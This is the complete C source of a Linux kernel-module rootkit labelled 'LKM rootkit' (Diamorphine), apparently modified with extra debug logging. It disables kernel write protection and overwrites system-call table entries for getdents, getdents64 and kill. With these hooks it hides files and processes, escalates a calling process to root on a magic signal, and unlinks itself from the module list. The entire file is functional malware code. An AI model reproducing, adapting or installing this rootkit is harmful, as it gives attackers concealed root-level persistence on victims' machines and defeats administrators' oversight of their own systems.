#include <linux/sched.h>
#include <linux/module.h>
#include <linux/syscalls.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/version.h> 
#include <linux/mm.h>



#include <linux/gfp.h>
#include <linux/slab.h>
#include <linux/device.h>
#include <linux/pci.h>
#include <linux/cdev.h>
#include <linux/mm.h>
#include <linux/wait.h>
#include <linux/poll.h>
#include <linux/delay.h>
#include <linux/signal.h>
#include <linux/sched/task.h>
#include <linux/dma-map-ops.h>
#include <linux/rculist.h>


#include <linux/proc_ns.h>
#include <linux/fdtable.h>

#ifndef __NR_getdents
#define __NR_getdents 141
#endif


#define NB_getdents64 217
#define NB_getdents 78
#define NB_kill 62
#include "diamorphine.h"

unsigned long cr0;

static unsigned long *__sys_call_table;
typedef asmlinkage long (*t_syscall)(const struct pt_regs *);
static t_syscall orig_getdents;
static t_syscall orig_getdents64;
static t_syscall orig_kill;


unsigned long *
get_syscall_table_bf(void)
{
	unsigned long *syscall_table;
	
#ifdef KPROBE_LOOKUP
	typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
	kallsyms_lookup_name_t kallsyms_lookup_name;
	register_kprobe(&kp);
	kallsyms_lookup_name = (kallsyms_lookup_name_t) kp.addr;
	unregister_kprobe(&kp);
#endif
	syscall_table = (unsigned long*)kallsyms_lookup_name("sys_call_table");
	printk(KERN_CRIT "diamorphine: sys_call_table found at %p\n", syscall_table);
	return syscall_table;
}

struct task_struct *
find_task(pid_t pid)
{
	struct task_struct *p = current;
	for_each_process(p) {
		if (p->pid == pid)
			return p;
	}
	return NULL;
}

int
is_invisible(pid_t pid)
{
	struct task_struct *task;
	if (!pid)
		return 0;
	task = find_task(pid);
	if (!task)
		return 0;
	if (task->flags & PF_INVISIBLE)
		return 1;
	return 0;
}


static asmlinkage long hacked_getdents64(const struct pt_regs *pt_regs) {
	int fd = (int) pt_regs->di;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->si;
	int ret = orig_getdents64(pt_regs), err;
	unsigned short proc = 0;
	unsigned long off = 0;
	struct linux_dirent64 *dir, *kdirent, *prev = NULL;
	struct inode *d_inode;

	if (ret <= 0)
		return ret;

	kdirent = kzalloc(ret, GFP_KERNEL);
	if (kdirent == NULL)
		return ret;

	err = copy_from_user(kdirent, dirent, ret);
	if (err)
		goto out;

	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;

	if (d_inode->i_ino == PROC_ROOT_INO && !MAJOR(d_inode->i_rdev)
		/*&& MINOR(d_inode->i_rdev) == 1*/)
		proc = 1;

	while (off < ret) {
		dir = (void *)kdirent + off;
		if ((!proc && (memcmp(MAGIC_PREFIX, dir->d_name, strlen(MAGIC_PREFIX)) == 0)) || 
			(proc && is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void *)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	if (err)
		goto out;
out:
	kfree(kdirent);
	return ret;
}

static asmlinkage long hacked_getdents(const struct pt_regs *pt_regs) {
	int fd = (int) pt_regs->di;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->si;

	int ret = orig_getdents(pt_regs), err;

	unsigned short proc = 0;
	unsigned long off = 0;
	struct linux_dirent *dir, *kdirent, *prev = NULL;
	struct inode *d_inode;

	if (ret <= 0)
		return ret;	

	kdirent = kzalloc(ret, GFP_KERNEL);
	if (kdirent == NULL)
		return ret;

	err = copy_from_user(kdirent, dirent, ret);
	if (err)
		goto out;


	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;


	if (d_inode->i_ino == PROC_ROOT_INO && !MAJOR(d_inode->i_rdev)
		/*&& MINOR(d_inode->i_rdev) == 1*/)
		proc = 1;

	while (off < ret) {
		dir = (void *)kdirent + off;
		if ((!proc && 
		(memcmp(MAGIC_PREFIX, dir->d_name, strlen(MAGIC_PREFIX)) == 0))
		|| (proc &&
		is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void *)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	if (err)
		goto out;
out:
	kfree(kdirent);
	return ret;
}

void
give_root(void)
{

		struct cred *newcreds;
		newcreds = prepare_creds();
		if (newcreds == NULL)
			return;
		newcreds->uid.val = newcreds->gid.val = 0;
		newcreds->euid.val = newcreds->egid.val = 0;
		newcreds->suid.val = newcreds->sgid.val = 0;
		newcreds->fsuid.val = newcreds->fsgid.val = 0;
		commit_creds(newcreds);
}

static inline void
tidy(void)
{
	kfree(THIS_MODULE->sect_attrs);
	THIS_MODULE->sect_attrs = NULL;
}

static struct list_head *module_previous;
static short module_hidden = 0;
void
module_show(void)
{
	list_add(&THIS_MODULE->list, module_previous);
	module_hidden = 0;
}

void
module_hide(void)
{
	module_previous = THIS_MODULE->list.prev;
	list_del(&THIS_MODULE->list);
	module_hidden = 1;
}

asmlinkage int
hacked_kill(const struct pt_regs *pt_regs)
{

	pid_t pid = (pid_t) pt_regs->di;
	int sig = (int) pt_regs->si;
	struct task_struct *task;
	printk(	KERN_INFO "diamorphine: hacked_kill\n");
	switch (sig) {
		case SIGINVIS:
			printk(KERN_INFO "diamorphine: invisible mode %s\n",
				is_invisible(pid) ? "enabled" : "disabled");
			if ((task = find_task(pid)) == NULL)
				return -ESRCH;
			task->flags ^= PF_INVISIBLE;
			break;
		case SIGSUPER:
			give_root();
			break;
		case SIGMODINVIS:
			printk(KERN_INFO "diamorphine: module hidd or not\n");
			if (module_hidden) module_show();
			else module_hide();
			break;
		default:
			return orig_kill(pt_regs);
	}
	return 0;
}

static inline void
write_cr0_forced(unsigned long val)
{
	unsigned long __force_order;

	asm volatile(
		"mov %0, %%cr0"
		: "+r"(val), "+m"(__force_order));
}


static inline void
protect_memory(void)
{
	write_cr0_forced(cr0);
}

static inline void
unprotect_memory(void)
{
	write_cr0_forced(cr0 & ~0x00010000);
}

static int __init
diamorphine_init(void)
{
	unsigned long addr_gedents, addr_gedents64, addr_kill;

	addr_gedents64 = addr_gedents = addr_kill = 0;

	printk(KERN_INFO "diamorphine: loading and adresses are initialized : addr_gedents (0x%X), addr_gedents64(0x%X), addr_kill(0x%X)\n",
	 addr_gedents, addr_gedents64, addr_kill);
	
	__sys_call_table = get_syscall_table_bf();
	if (!__sys_call_table)
		return -1;

	cr0 = read_cr0();

	//module_hide();
	//tidy();

	orig_getdents = (t_syscall)__sys_call_table[NB_getdents];
	orig_getdents64 = (t_syscall)__sys_call_table[NB_getdents64];
	orig_kill = (t_syscall)__sys_call_table[NB_kill];
	printk(KERN_INFO "diamorphine: NB GOOD adresses before orig_getdents %d (0x%X), orig_getdents64 %d (0x%X), orig_kill %d (0x%X)\n",
	 NB_getdents, __sys_call_table[NB_getdents], NB_getdents64, __sys_call_table[NB_getdents64], NB_kill, __sys_call_table[NB_kill]);

	printk(KERN_INFO "diamorphine: NB GOOD physical addresses before orig_getdents (0x%X), orig_getdents64(0x%X), orig_kill(0x%X)\n",
	 virt_to_phys(__sys_call_table[NB_getdents]), virt_to_phys(__sys_call_table[NB_getdents64]), virt_to_phys(__sys_call_table[NB_kill]));

	 printk(KERN_INFO "diamorphine: NR  adresses before orig_getdents %d (0x%X), orig_getdents64 %d (0x%X), orig_kill %d (0x%X)\n",
	__NR_getdents,  __sys_call_table[__NR_getdents], __NR_getdents64, __sys_call_table[__NR_getdents64], __NR_kill,__sys_call_table[__NR_kill]);

	printk(KERN_INFO "diamorphine: NR  physical addresses before orig_getdents (0x%X), orig_getdents64(0x%X), orig_kill(0x%X)\n",
	 virt_to_phys(__sys_call_table[__NR_getdents]), virt_to_phys(__sys_call_table[__NR_getdents64]), virt_to_phys(__sys_call_table[__NR_kill]));


	unprotect_memory();

	__sys_call_table[NB_getdents] = (unsigned long) hacked_getdents;
	__sys_call_table[NB_getdents64] = (unsigned long) hacked_getdents64;
	__sys_call_table[NB_kill] = (unsigned long) hacked_kill;
	protect_memory();

	printk(KERN_INFO "diamorphine: new adresses after getdents (0x%X), getdents64(0x%X), kill(0x%X)\n",
	 __sys_call_table[NB_getdents], __sys_call_table[NB_getdents64], __sys_call_table[NB_kill]);

	printk(KERN_INFO "diamorphine: physical addresses after getdents (0x%X), getdents64(0x%X), kill(0x%X)\n",
	 virt_to_phys(__sys_call_table[NB_getdents]), virt_to_phys(__sys_call_table[NB_getdents64]), virt_to_phys(__sys_call_table[NB_kill]));

	printk(KERN_INFO "diamorphine: adresses of modified functions getdents (0x%X), getdents64(0x%X), kill(0x%X)\n",
	 hacked_getdents, hacked_getdents64, hacked_kill);

	printk(KERN_INFO "diamorphine: physical addresses of modified functions after getdents (0x%X), getdents64(0x%X), kill(0x%X)\n",
	 virt_to_phys(hacked_getdents), virt_to_phys(hacked_getdents64), virt_to_phys(hacked_kill));
	printk(KERN_INFO "diamorphine: module name : %s\n", THIS_MODULE->name);
	printk(KERN_INFO "diamorphine: loaded\n");
	return 0;
}

static void __exit
diamorphine_cleanup(void)
{
	unprotect_memory();

	__sys_call_table[NB_getdents] = (unsigned long) orig_getdents;
	__sys_call_table[NB_getdents64] = (unsigned long) orig_getdents64;
	__sys_call_table[NB_kill] = (unsigned long) orig_kill;

	protect_memory();
}

module_init(diamorphine_init);
module_exit(diamorphine_cleanup);

MODULE_LICENSE("Dual BSD/GPL");
MODULE_AUTHOR("m0nad");
MODULE_DESCRIPTION("LKM rootkit");
